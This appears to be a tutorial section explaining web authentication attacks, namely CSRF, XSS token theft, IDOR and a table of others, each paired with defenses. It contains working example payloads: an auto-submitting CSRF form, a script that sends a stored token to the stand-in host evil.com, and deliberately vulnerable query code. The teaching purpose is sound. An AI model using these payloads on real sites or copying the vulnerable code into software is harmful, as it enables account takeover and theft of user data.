## Security attacks on auth

### Attack 1: CSRF (Cross-Site Request Forgery)

**The cause:** the browser **sends cookies automatically** to a server, even when the request was started by a different website.

**The setup:** you're logged into `bank.com`. Your browser holds `Cookie: session_id=a8f3k2m9x7q1w4e6`.

**The attack:** you open `evil.com`, and its page contains:
```html
<form action="https://bank.com/transfer" method="POST" id="f">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="50000">
</form>
<script>document.getElementById("f").submit();</script>
```

Your browser sends:
```
POST /transfer HTTP/1.1
Host: bank.com
Cookie: session_id=a8f3k2m9x7q1w4e6          ← attached automatically
Content-Type: application/x-www-form-urlencoded
Content-Length: 25

to=attacker&amount=50000
```

bank.com sees a valid session cookie, so the transfer goes through. The attacker never saw your cookie. They made **your browser** use it.

**Prevention:**

| Defense | How it works |
|---|---|
| `SameSite=Lax` or `Strict` on the cookie | The browser doesn't attach the cookie to cross-site POST requests. This is the main defense today. |
| CSRF token | The server puts a random value in its own forms (`<input name="csrf_token" value="r4nd0m">`) and requires it on POST. evil.com can't read it, so it can't include it. |
| Check the `Origin` header | The browser sets `Origin: https://evil.com` on the request, and the server rejects origins that aren't its own. |
| Use an `Authorization: Bearer` header | Browsers never attach it automatically, so CSRF doesn't apply. |

### Attack 2: XSS (Cross-Site Scripting) token theft

**The cause:** the attacker gets **their JavaScript to run on your site's page**, usually through user input that the site displays without escaping.

**The setup:** shop.com shows product reviews exactly as they were typed. The attacker posts this review:
```html
Great product! <script>fetch("https://evil.com/steal?t=" + localStorage.getItem("token"))</script>
```

Every user who opens that page runs the script. The browser sends the attacker:
```
GET /steal?t=eyJhbGciOiJIUzI1NiJ9... HTTP/1.1
Host: evil.com
```

The attacker now has the victim's token and uses it:
```
GET /orders HTTP/1.1
Host: shop.com
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9...
```

**Prevention:**

| Defense | How it works |
|---|---|
| Escape output | Display `<script>` as text (`&lt;script&gt;`), never as HTML. Frameworks like React do this by default. |
| `HttpOnly` cookie for tokens | JavaScript can't read it, so the script can't steal it |
| Don't store tokens in `localStorage` | Any script on the page can read `localStorage` |
| `Content-Security-Policy` header | `Content-Security-Policy: script-src 'self'` makes the browser refuse inline scripts and scripts from other domains |
| Short token expiry | A stolen token stops working soon |

**The trade-off between attacks 1 and 2:**
- Token in an `HttpOnly` cookie: safe from XSS theft, but needs CSRF protection
- Token in `localStorage` + `Authorization` header: safe from CSRF, but vulnerable to XSS theft
- A common choice: an `HttpOnly; Secure; SameSite=Lax` cookie

### Attack 3: IDOR (Insecure Direct Object Reference)

**The cause:** the server authenticates the user, but **doesn't check that the user owns the resource**.

**The setup:** amit is logged in and views his own order:
```
GET /orders/42 HTTP/1.1
Host: api.shop.com
Authorization: Bearer <amit's valid token>
```

**The attack:** amit changes the number:
```
GET /orders/43 HTTP/1.1
Host: api.shop.com
Authorization: Bearer <amit's valid token>
```

The vulnerable server code:
```python
order = db.query("SELECT * FROM orders WHERE id = %s", [order_id])
return order       # returns ravi's order: name, address, phone
```

A script that loops through 1 to 1,000,000 downloads every customer's data.

**Prevention:**
```python
order = db.query(
    "SELECT * FROM orders WHERE id = %s AND owner_id = %s",
    [order_id, current_user.id]
)
if not order:
    return 404
```

| Defense | How it works |
|---|---|
| An ownership check on every resource access | `AND owner_id = current_user` |
| Random IDs (UUIDs) | `/orders/9b2e4f1c-...` can't be guessed. This **adds** protection but does not replace the ownership check. |
| Test it | Call the API with user A's token on user B's resource. The result should be 403 or 404. |

IDOR is the most common API vulnerability. It's #1 in the OWASP API Security Top 10, under the name "Broken Object Level Authorization."

### Other attacks to know

| Attack | What happens | Prevention |
|---|---|---|
| **Brute force** | Trying thousands of passwords on one account | Rate limiting, account lockout, CAPTCHA |
| **Credential stuffing** | Using username/password pairs leaked from other sites | MFA, breached-password checks |
| **Token leakage in URLs** | `?token=...` ends up in server logs and browser history | Send tokens in headers, never in URLs |
| **Replay** | Resending a captured valid request | Short expiry; timestamps in signed requests (HMAC) |
| **JWT `alg: none`** | Attacker sets the header to `{"alg":"none"}` and removes the signature. A badly built server accepts it. | The server must enforce the expected algorithm, e.g. `jwt.decode(token, key, algorithms=["RS256"])` |
| **Plaintext password storage** | A database leak exposes every password | Store only bcrypt or argon2 hashes |
| **Missing HTTPS** | Credentials readable on the network | HTTPS everywhere + `Strict-Transport-Security` header |

### Summary

| Attack | Targets | Root cause | Main fix |
|---|---|---|---|
| CSRF | Cookie sessions | Browser sends cookies automatically | `SameSite` cookie, CSRF token |
| XSS theft | Tokens readable by JavaScript | Attacker's script runs on your page | Escape output, `HttpOnly`, CSP |
| IDOR | Any API | Missing ownership check | `WHERE owner_id = current_user` |

That covers the whole topic. You've now been through HTTP and HTTPS, the authentication methods (Basic, Digest, API key, tokens, cookies, OAuth), service-to-service auth, authorization models, and the attacks. A good way to lock it in is to build a small FastAPI app that has each method plus the defenses, and then try the attacks against it.